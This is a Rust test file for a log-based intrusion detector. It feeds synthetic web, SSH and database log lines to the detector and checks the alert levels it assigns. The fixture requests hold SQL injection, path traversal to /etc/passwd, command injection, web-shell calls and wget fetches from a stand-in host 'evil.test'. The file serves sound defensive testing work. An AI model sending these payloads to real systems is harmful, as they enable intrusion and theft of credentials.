//! Whole attacks and ordinary days, from log lines to levels.
#![expect(clippy::unwrap_used)]

use awas::detect::Detector;
use awas::engine::{Engine, Incident, Level};
use awas::net::Allowlist;
use awas::parse::{Format, parse_line};
use awas::rules::Rules;
use chrono::DateTime;

const START: i64 = 1_797_476_400;

fn run(lines: &[String]) -> Vec<Incident> {
    run_with(lines, &[])
}

fn run_with(lines: &[String], allow: &[String]) -> Vec<Incident> {
    let rules = Rules::load(None).unwrap();
    let allow = Allowlist::new(allow).unwrap();
    let mut detector = Detector::default();
    let mut engine = Engine::new(60.0, 1, Vec::new());
    let mut all = Vec::new();
    for line in lines {
        let record = parse_line(Format::Auto, line, START + 90 * 86_400);
        let record = record.unwrap_or_else(|| panic!("not understood: {line}"));
        for signal in detector.observe(&record, &rules, &allow, 24) {
            all.extend(engine.apply(&signal, &rules));
        }
    }
    all.extend(engine.into_ranked());
    all
}

fn find<'a>(incidents: &'a [Incident], source: &str) -> &'a Incident {
    incidents
        .iter()
        .find(|i| i.source == source)
        .unwrap_or_else(|| panic!("no incident for {source}: {incidents:#?}"))
}

fn web(at: i64, ip: &str, request: &str, status: u16, bytes: u64, ua: &str) -> String {
    let time = DateTime::from_timestamp(START + at, 0)
        .unwrap()
        .format("%d/%b/%Y:%H:%M:%S +0000");
    format!(r#"{ip} - - [{time}] "{request} HTTP/1.1" {status} {bytes} "-" "{ua}""#)
}

fn auth(at: i64, program: &str, message: &str) -> String {
    let time = DateTime::from_timestamp(START + at, 0)
        .unwrap()
        .format("%Y-%m-%dT%H:%M:%S%.6f+00:00");
    format!("{time} web-1 {program}[77]: {message}")
}

fn failed(at: i64, ip: &str, user: &str) -> String {
    auth(
        at,
        "sshd",
        &format!("Failed password for {user} from {ip} port 4000 ssh2"),
    )
}

const BROWSER: &str = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Safari/605.1.15";

#[test]
fn one_blocked_probe_is_low() {
    let found = run(&[web(
        0,
        "198.51.100.1",
        "GET /item?id=1%27%20or%201=1--",
        404,
        10,
        BROWSER,
    )]);
    assert_eq!(find(&found, "198.51.100.1").level, Level::Low);
}

#[test]
fn persistent_attacks_of_several_kinds_are_high_but_never_critical() {
    let mut lines = Vec::new();
    for i in 0..200 {
        lines.push(web(
            i,
            "198.51.100.1",
            "GET /item?id=1%27%20UNION%20SELECT%201--",
            500,
            10,
            "sqlmap/1.7",
        ));
        lines.push(web(
            i,
            "198.51.100.1",
            "GET /?f=../../../../etc/passwd",
            500,
            10,
            "sqlmap/1.7",
        ));
        lines.push(web(
            i,
            "198.51.100.1",
            "GET /?x=$(id)",
            500,
            10,
            "sqlmap/1.7",
        ));
    }
    let found = run(&lines);
    let incident = find(&found, "198.51.100.1");
    assert_eq!(incident.level, Level::High, "{incident:#?}");
    assert_eq!(found.len(), 1);
}

#[test]
fn slow_probes_fade() {
    let hourly = |gap: i64| -> Vec<String> {
        (0..6)
            .map(|i| {
                web(
                    i * gap,
                    "198.51.100.1",
                    "GET /?q=1%27%20or%201=1--",
                    404,
                    1,
                    BROWSER,
                )
            })
            .collect()
    };
    let slow = find(&run(&hourly(6 * 3_600)), "198.51.100.1").score;
    let fast = find(&run(&hourly(10)), "198.51.100.1").score;
    assert!(slow < 10.0 && fast > 30.0, "slow {slow}, fast {fast}");
}

#[test]
fn ssh_background_noise_is_medium_at_most() {
    let lines: Vec<String> = (0..500)
        .map(|i| {
            failed(
                i,
                "198.51.100.7",
                if i % 2 == 0 {
                    "root"
                } else {
                    "invalid user admin"
                },
            )
        })
        .collect();
    let found = run(&lines);
    assert_eq!(find(&found, "198.51.100.7").level, Level::Medium);
}

#[test]
fn login_after_failures_is_critical_and_followed() {
    let mut lines: Vec<String> = (0..40)
        .map(|i| failed(i, "198.51.100.7", "deploy"))
        .collect();
    lines.push(auth(
        50,
        "sshd",
        "Accepted password for deploy from 198.51.100.7 port 4001 ssh2",
    ));
    let found = run(&lines);
    let incident = find(&found, "198.51.100.7");
    assert_eq!(
        (incident.level, incident.evidence.len()),
        (Level::Critical, 1)
    );

    lines.push(auth(
        90,
        "sudo",
        "   deploy : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/sbin/useradd eve",
    ));
    lines.push(auth(
        91,
        "useradd",
        "new user: name=eve, UID=1005, GID=1005, home=/home/eve, shell=/bin/bash, from=/dev/pts/0",
    ));
    let found = run(&lines);
    let incident = find(&found, "198.51.100.7");
    assert!(incident.score >= 95.0 && incident.rules.contains_key("host.post-compromise"));
}

#[test]
fn people_who_mistype_or_use_keys_are_not_attackers() {
    let mut lines: Vec<String> = (0..3).map(|i| failed(i, "198.51.100.8", "bob")).collect();
    lines.push(auth(
        9,
        "sshd",
        "Accepted password for bob from 198.51.100.8 port 1 ssh2",
    ));
    lines.extend((0..20).map(|i| failed(100 + i, "198.51.100.9", "carol")));
    lines.push(auth(
        130,
        "sshd",
        "Accepted publickey for carol from 198.51.100.9 port 1 ssh2: ED25519 SHA256:x",
    ));
    let found = run(&lines);
    assert_eq!(find(&found, "198.51.100.8").level, Level::Low);
    assert!(find(&found, "198.51.100.9").level < Level::Critical);
}

#[test]
fn one_invalid_user_try_counts_once() {
    let found = run(&[
        auth(0, "sshd", "Invalid user hunter2 from 198.51.100.7 port 1"),
        failed(1, "198.51.100.7", "invalid user hunter2"),
        auth(
            2,
            "sshd",
            "Connection closed by invalid user hunter2 198.51.100.7 port 1 [preauth]",
        ),
    ]);
    let incident = find(&found, "198.51.100.7");
    assert_eq!(incident.events, 1);
    // It may be a password typed in the wrong field.
    assert!(!serde_json::to_string(incident).unwrap().contains("hunter2"));
}

#[test]
fn distributed_attack_is_found_by_account() {
    let lines: Vec<String> = (0..30)
        .map(|i| failed(i, &format!("198.51.100.{i}"), "root"))
        .collect();
    let found = run(&lines);
    assert!(find(&found, "account:root").level >= Level::Medium);
}

#[test]
fn exposed_file_is_high_unless_it_is_the_home_page() {
    let exposed = run(&[web(0, "198.51.100.1", "GET /.env", 200, 812, BROWSER)]);
    assert_eq!(find(&exposed, "198.51.100.1").level, Level::High);

    // Single-page apps answer every address with the same page.
    let app = run(&[
        web(0, "203.0.113.50", "GET /", 200, 1500, BROWSER),
        web(1, "198.51.100.1", "GET /.env", 200, 1500, BROWSER),
        web(
            2,
            "198.51.100.1",
            "GET /uploads/shell.php",
            200,
            1500,
            BROWSER,
        ),
    ]);
    assert_eq!(find(&app, "198.51.100.1").level, Level::Low);
}

#[test]
fn web_shell_in_use_after_an_exploit_is_critical() {
    let mut lines = vec![web(
        0,
        "198.51.100.1",
        "POST /upload?x=;wget%20http://evil.test/a.php",
        500,
        10,
        BROWSER,
    )];
    for i in 1..5 {
        lines.push(web(
            i,
            "198.51.100.1",
            "POST /uploads/a.php?cmd=id",
            200,
            90 + i as u64,
            BROWSER,
        ));
    }
    let found = run(&lines);
    assert_eq!(find(&found, "198.51.100.1").level, Level::Critical);
}

#[test]
fn web_login_brute_force() {
    let mut lines: Vec<String> = (0..30)
        .map(|i| web(i, "198.51.100.1", "POST /wp-login.php", 200, 4000, BROWSER))
        .collect();
    assert_eq!(find(&run(&lines), "198.51.100.1").level, Level::Medium);
    lines.push(web(
        40,
        "198.51.100.1",
        "POST /wp-login.php",
        302,
        0,
        BROWSER,
    ));
    assert_eq!(find(&run(&lines), "198.51.100.1").level, Level::High);
}

#[test]
fn ordinary_day_is_silent() {
    let mut lines = Vec::new();
    let pages = [
        "/",
        "/about",
        "/search?q=student+union+select+committee",
        "/blog/how-to-drop-a-table-in-sql",
        "/api/orders?sort=price&order=desc&id=5",
        "/assets/app.js?v=1.2.3",
        "/login?next=/account",
        "/products?filter[price]=10",
        "/search?q=it%27s+10+or+20%25+off",
        "/.well-known/security.txt",
        "/docs/../docs/intro",
        "/images/photo.jpg",
        "/share?u=https://example.com/a?b=c",
        "/search?q=O%27Reilly%20and%20sons",
        "/api/data?fields=id,name&where=active",
        "/users/5/sessions",
        "/?utm_source=x&utm_campaign=sleep%20week",
        "/search?q=rock+%26+roll+%7C+jazz",
        "/wiki/Cat_(Unix)",
        "/calendar?on=monday&load=1",
    ];
    for i in 0..400_i64 {
        let page = pages[usize::try_from(i).unwrap() % pages.len()];
        lines.push(web(
            i,
            &format!("203.0.113.{}", i % 40),
            &format!("GET {page}"),
            200,
            900 + i as u64 * 100,
            BROWSER,
        ));
    }
    lines.push(web(
        500,
        "203.0.113.5",
        "GET /favicon.ico",
        404,
        10,
        BROWSER,
    ));
    lines.push(web(501, "203.0.113.5", "POST /login", 401, 10, BROWSER));
    lines.push(web(505, "203.0.113.5", "POST /login", 302, 10, BROWSER));
    lines.push(auth(
        0,
        "sshd",
        "Accepted publickey for bob from 203.0.113.5 port 1 ssh2: ED25519 SHA256:x",
    ));
    lines.push(auth(
        60,
        "sudo",
        "     bob : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/apt update",
    ));
    let found = run(&lines);
    assert!(found.is_empty(), "{found:#?}");
}

#[test]
fn learns_before_reporting_new_things() {
    let login = |at: i64, ip: &str| {
        auth(
            at,
            "sshd",
            &format!("Accepted publickey for bob from {ip} port 1 ssh2: ED25519 SHA256:x"),
        )
    };
    let day = 86_400;
    let found = run(&[
        login(0, "203.0.113.5"),
        login(60, "203.0.113.6"),
        login(2 * day, "203.0.113.6"),
        login(3 * day, "203.0.113.7"),
    ]);
    assert_eq!(found.len(), 1);
    assert!(
        find(&found, "203.0.113.7")
            .rules
            .contains_key("ssh.new-address")
    );
}

#[test]
fn root_rights_for_a_new_user_are_critical() {
    let found = run(&[auth(
        0,
        "useradd",
        "new user: name=toor, UID=0, GID=0, home=/root, shell=/bin/bash, from=none",
    )]);
    assert_eq!(find(&found, "user:toor").level, Level::Critical);
}

#[test]
fn allowlist_and_quiet_day() {
    let probe = |at: i64| web(at, "198.51.100.1", "GET /?q=<script>", 404, 1, BROWSER);
    assert!(run_with(&[probe(0)], &["198.51.100.0/24".into()]).is_empty());
    let found = run(&[probe(0), probe(10), probe(3 * 86_400)]);
    assert_eq!(found.len(), 2, "a quiet day ends an incident");
}

#[test]
fn weak_evidence_cannot_hide_strong_evidence() {
    let mut lines: Vec<String> = (0..30)
        .map(|i| {
            web(
                i,
                "198.51.100.7",
                &format!("GET /{i}/.env"),
                200,
                5_000 + i as u64,
                BROWSER,
            )
        })
        .collect();
    lines.extend((31..60).map(|i| failed(i, "198.51.100.7", "root")));
    lines.push(auth(
        61,
        "sshd",
        "Accepted password for root from 198.51.100.7 port 4001 ssh2",
    ));
    assert_eq!(find(&run(&lines), "198.51.100.7").level, Level::Critical);
}

#[test]
fn advice_follows_the_evidence() {
    let found = run(&[
        web(0, "198.51.100.1", "GET /.env", 200, 812, BROWSER),
        web(
            1,
            "198.51.100.1",
            "GET /?x=;wget%20http://evil.test/a",
            404,
            10,
            BROWSER,
        ),
    ]);
    let rules = Rules::load(None).unwrap();
    let main = awas::notify::main_rule(find(&found, "198.51.100.1"), &rules).unwrap();
    assert_eq!(main.id, "web.sensitive-file");
}

#[test]
fn a_leak_cannot_be_hidden_behind_the_home_page() {
    let get = |at, ip, path: &str, bytes| web(at, ip, &format!("GET {path}"), 200, bytes, BROWSER);
    let found = run(&[
        get(0, "203.0.113.50", "/", 850),
        get(1, "198.51.100.1", "/?s=AAAA", 812),
        get(2, "198.51.100.1", "/.env", 812),
    ]);
    assert_eq!(find(&found, "198.51.100.1").level, Level::High);

    // After a few different probes it is clear that everything gets the same answer.
    let mut lines = vec![
        get(0, "198.51.100.1", "/.env", 700),
        get(1, "198.51.100.1", "/.git/config", 700),
    ];
    for (i, path) in ["/backup.sql", "/.aws/credentials", "/id_rsa"]
        .iter()
        .enumerate()
    {
        lines.push(get(10 + i as i64, "198.51.100.2", path, 700));
    }
    assert!(find(&run(&lines), "198.51.100.2").evidence.is_empty());
}

#[test]
fn harmless_scripts_in_image_folders_are_not_web_shells() {
    let get = |at: i64, ip: &str| web(at, ip, "GET /images/thumb.php?f=a.jpg", 200, 900, BROWSER);
    let day = 86_400;
    let lines: Vec<String> = (0..20)
        .map(|i| get(i, "203.0.113.5"))
        .chain((0..20).map(|i| get(3 * day + i, "203.0.113.6")))
        .collect();
    assert!(run(&lines).iter().all(|i| i.evidence.is_empty()));

    // A script that appears later is another matter.
    let mut lines = vec![get(0, "203.0.113.5")];
    for i in 0..6 {
        lines.push(web(
            3 * day + i,
            "198.51.100.1",
            "POST /uploads/x.php",
            200,
            40 + i as u64,
            BROWSER,
        ));
    }
    let found = run(&lines);
    let shell = find(&found, "198.51.100.1");
    assert_eq!(
        (shell.level, shell.evidence.len()),
        (Level::High, 1),
        "{shell:#?}"
    );
}

#[test]
fn shared_addresses_and_tokens_are_not_broken_into() {
    let post = |at, path: &str, status| {
        web(
            at,
            "203.0.113.5",
            &format!("POST {path}"),
            status,
            10,
            BROWSER,
        )
    };
    // An office: people log in all the time, and some mistype.
    let mut lines: Vec<String> = (0..5).map(|i| post(i * 60, "/login", 302)).collect();
    for i in 0..12 {
        lines.push(post(400 + i * 10, "/login", 401));
    }
    lines.push(post(530, "/login", 302));
    let found = run(&lines);
    assert!(
        find(&found, "203.0.113.5").level < Level::High,
        "{found:#?}"
    );

    // Expired tokens.
    let mut lines: Vec<String> = (0..12).map(|i| post(i, "/oauth/token", 401)).collect();
    lines.push(post(13, "/oauth/token", 200));
    assert!(run(&lines).is_empty());
}

#[test]
fn sudo_arguments_are_never_shown() {
    let mut lines: Vec<String> = (0..12)
        .map(|i| failed(i, "198.51.100.7", "deploy"))
        .collect();
    lines.push(auth(
        20,
        "sshd",
        "Accepted password for deploy from 198.51.100.7 port 1 ssh2",
    ));
    for command in [
        "/usr/bin/env DB_PASS=hunter2 app",
        "/usr/bin/docker login -p hunter2",
        "/usr/bin/mysql -e ALTER USER a IDENTIFIED BY 'hunter2'",
        "/usr/bin/ldapsearch -w hunter2",
    ] {
        let text = format!("  deploy : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND={command}");
        lines.push(auth(30, "sudo", &text));
        let found = run(&lines);
        let stored = serde_json::to_string(find(&found, "198.51.100.7")).unwrap();
        let program = command.split(' ').next().unwrap();
        assert!(
            !stored.contains("hunter2") && stored.contains(program),
            "{stored}"
        );
    }
}

fn mysql(at: i64, ip: &str, user: &str) -> String {
    let time = DateTime::from_timestamp(START + at, 0)
        .unwrap()
        .format("%Y-%m-%dT%H:%M:%S%.6fZ");
    format!(
        "{time} 8 [Note] [MY-010926] [Server] Access denied for user '{user}'@'{ip}' (using password: YES)"
    )
}

fn mongo(at: i64, id: u32, ip: &str, port: u16, more: &str) -> String {
    let time = DateTime::from_timestamp(START + at, 0)
        .unwrap()
        .format("%Y-%m-%dT%H:%M:%S%.3f+00:00");
    format!(
        r#"{{"t":{{"$date":"{time}"}},"s":"I","c":"ACCESS","id":{id},"ctx":"conn1","msg":"x","attr":{{"client":"{ip}:{port}","user":"root","db":"shop"{more}}}}}"#
    )
}

#[test]
fn database_brute_force_alone_is_medium() {
    let lines: Vec<_> = (0..500).map(|i| mysql(i, "198.51.100.7", "root")).collect();
    let found = run(&lines);
    let incident = find(&found, "198.51.100.7");
    assert_eq!(incident.level, Level::Medium);
    assert_eq!(incident.events, 500);
}

#[test]
fn database_broken_into_and_wiped_is_critical() {
    let first = r#","isSpeculative":true"#;
    let mut lines = Vec::new();
    for i in 0..12_u16 {
        // MongoDB logs one try twice.
        lines.push(mongo(i.into(), 5_286_307, "198.51.100.7", 4000 + i, first));
        lines.push(mongo(i.into(), 5_286_307, "198.51.100.7", 4000 + i, ""));
    }
    lines.push(mongo(20, 5_286_306, "198.51.100.7", 5000, ""));
    lines.push(mongo(30, 20_337, "198.51.100.7", 5000, ""));
    let found = run(&lines);
    let incident = find(&found, "198.51.100.7");
    assert_eq!(incident.level, Level::Critical);
    assert_eq!(incident.rules["db.bruteforce"].count, 12);
    assert!(incident.rules.contains_key("host.post-compromise"));
}

#[test]
fn app_with_a_wrong_database_password_is_no_alert() {
    let mut lines: Vec<_> = (0..500_u16)
        .map(|i| mongo(i.into(), 5_286_307, "10.0.0.5", 4000 + i, ""))
        .collect();
    lines.push(mongo(600, 5_286_306, "10.0.0.5", 6000, ""));
    let found = run(&lines);
    assert!(find(&found, "10.0.0.5").level <= Level::Medium);
}

#[test]
fn redis_takeover() {
    let replica = |main: &str| {
        format!(
            "1:S 17 Dec 2026 10:47:33.860 * REPLICAOF {main}:6379 enabled (user request from 'id=5 addr=198.51.100.7:51622 laddr=172.28.0.2:6379 fd=12 cmd=slaveof user=default')"
        )
    };
    let found = run(&[replica("203.0.113.9")]);
    assert_eq!(find(&found, "198.51.100.7").level, Level::Critical);
    // Sentinel does this all the time.
    let found = run(&[replica("10.0.0.9")]);
    assert_eq!(find(&found, "198.51.100.7").level, Level::Low);
    let found = run(&[
        "1:M 17 Dec 2026 10:47:35.872 * Module 'system' loaded from /tmp/exp.so".to_string(),
    ]);
    assert_eq!(find(&found, "account:redis").level, Level::Critical);
}

#[test]
fn database_passwords_typed_as_names_are_not_shown() {
    let found = run(&[mysql(0, "198.51.100.7", "Sommer2026!")]);
    assert!(!format!("{found:?}").contains("Sommer2026"));
}

/// Reported from a real server: the owner's harmless test of a site that answers every address with
/// its normal page. The page contains its own address, so its size differs a little.
#[test]
fn harmless_test_of_a_single_page_app() {
    let mut lines = vec![web(0, "203.0.113.50", "GET /", 200, 48_210, BROWSER)];
    for (i, target) in [
        "/?id=1%27%20UNION%20SELECT%201,2--",
        "/products?q=%3Cscript%3Ealert(1)%3C/script%3E",
        "/.env",
        "/.git/config",
        "/wp-login.php",
    ]
    .iter()
    .enumerate()
    {
        let at = i64::try_from(i).unwrap() + 1;
        let size = 48_210 + target.len() as u64;
        lines.push(web(
            at,
            "198.51.100.1",
            &format!("GET {target}"),
            200,
            size,
            "curl/8.5.0",
        ));
    }
    let found = run(&lines);
    let incident = find(&found, "198.51.100.1");
    assert!(incident.level <= Level::Medium, "{incident:#?}");
    assert!(incident.evidence.is_empty());
    assert!(incident.rules.values().all(|hit| hit.answered == 0));
}

#[test]
fn a_small_leak_is_not_taken_for_the_home_page() {
    let found = run(&[
        web(0, "203.0.113.50", "GET /", 200, 1_500, BROWSER),
        web(1, "198.51.100.1", "GET /.env", 200, 1_501, BROWSER),
    ]);
    assert_eq!(find(&found, "198.51.100.1").level, Level::High);
}

#[test]
fn an_answer_to_a_parameter_is_no_success() {
    let found = run(&[
        web(
            0,
            "198.51.100.1",
            "GET /?id=1%27%20UNION%20SELECT%201,2--",
            200,
            900,
            BROWSER,
        ),
        web(
            1,
            "198.51.100.1",
            "GET /cgi-bin/luci/;stok=/locale",
            200,
            70,
            BROWSER,
        ),
    ]);
    let rules = &find(&found, "198.51.100.1").rules;
    assert_eq!(rules["web.sqli"].answered, 0);
    assert_eq!(rules["web.known-exploit"].answered, 1);
}

/// Every server on the internet gets these all day.
#[test]
fn random_scanning_stays_medium() {
    // One of everything, as a harmless test does.
    let mixed: Vec<_> = [
        "/?id=1%27%20UNION%20SELECT%201,2--",
        "/?cmd=;cat%20/etc/passwd",
        "/?f=../../../etc/shadow",
        "/?q=%3Cscript%3Ealert(1)%3C/script%3E",
        "/.env",
        "/.git/config",
        "/wp-login.php",
        "/cgi-bin/luci/;stok=/locale",
    ]
    .iter()
    .zip(0..)
    .map(|(target, at)| {
        web(
            at,
            "198.51.100.1",
            &format!("GET {target}"),
            404,
            150,
            "sqlmap/1.8",
        )
    })
    .collect();
    // A list of 400 files that may have leaked.
    let files: Vec<_> = (0..400)
        .map(|i| {
            web(
                i / 10,
                "198.51.100.1",
                &format!("GET /app{i}/.env"),
                404,
                150,
                BROWSER,
            )
        })
        .collect();
    // Seen on a real server: 565 tries of one hole in Microsoft Exchange, which was not there.
    let exchange: Vec<_> = (0..565)
        .map(|i| {
            web(
                i / 10,
                "198.51.100.1",
                &format!("GET /owa/..%2f..%2fweb.config/{i}"),
                404,
                150,
                BROWSER,
            )
        })
        .collect();
    // And a list of pages with holes that are not there either.
    let pages: Vec<_> = (0..300)
        .map(|i| {
            web(
                i / 10,
                "198.51.100.1",
                &format!("GET /p{i}.php?f=../../../etc/passwd"),
                404,
                150,
                BROWSER,
            )
        })
        .collect();
    for lines in [mixed, files, exchange, pages] {
        let found = run(&lines);
        let incident = find(&found, "198.51.100.1");
        assert_eq!(incident.level, Level::Medium, "{incident:#?}");
    }
}

#[test]
fn somebody_who_keeps_attacking_the_app_is_high() {
    let attack = |i: i64| {
        let request = format!("GET /item?id={i}%27%20UNION%20SELECT%20{i},2--");
        let other = format!("GET /item?id=;cat%20/etc/passwd&n={i}");
        let request = if i % 2 == 0 { request } else { other };
        web(i, "198.51.100.1", &request, 500, 90, BROWSER)
    };
    let few = run(&(0..40).map(attack).collect::<Vec<_>>());
    assert_eq!(find(&few, "198.51.100.1").level, Level::Medium);
    // Behind a redirect, the same is only a scanner.
    let moved: Vec<_> = (0..200)
        .map(|i| attack(i).replace(" 500 90 ", " 301 90 "))
        .collect();
    assert_eq!(find(&run(&moved), "198.51.100.1").level, Level::Medium);
    // An API has its input in the path.
    let api: Vec<_> = (0..200)
        .map(|i| {
            web(
                i,
                "198.51.100.1",
                &format!("GET /items/{i}%27%20UNION%20SELECT%201,2--"),
                500,
                90,
                BROWSER,
            )
        })
        .collect();
    assert_eq!(find(&run(&api), "198.51.100.1").level, Level::High);
    let many = run(&(0..200).map(attack).collect::<Vec<_>>());
    assert_eq!(find(&many, "198.51.100.1").level, Level::High);
}
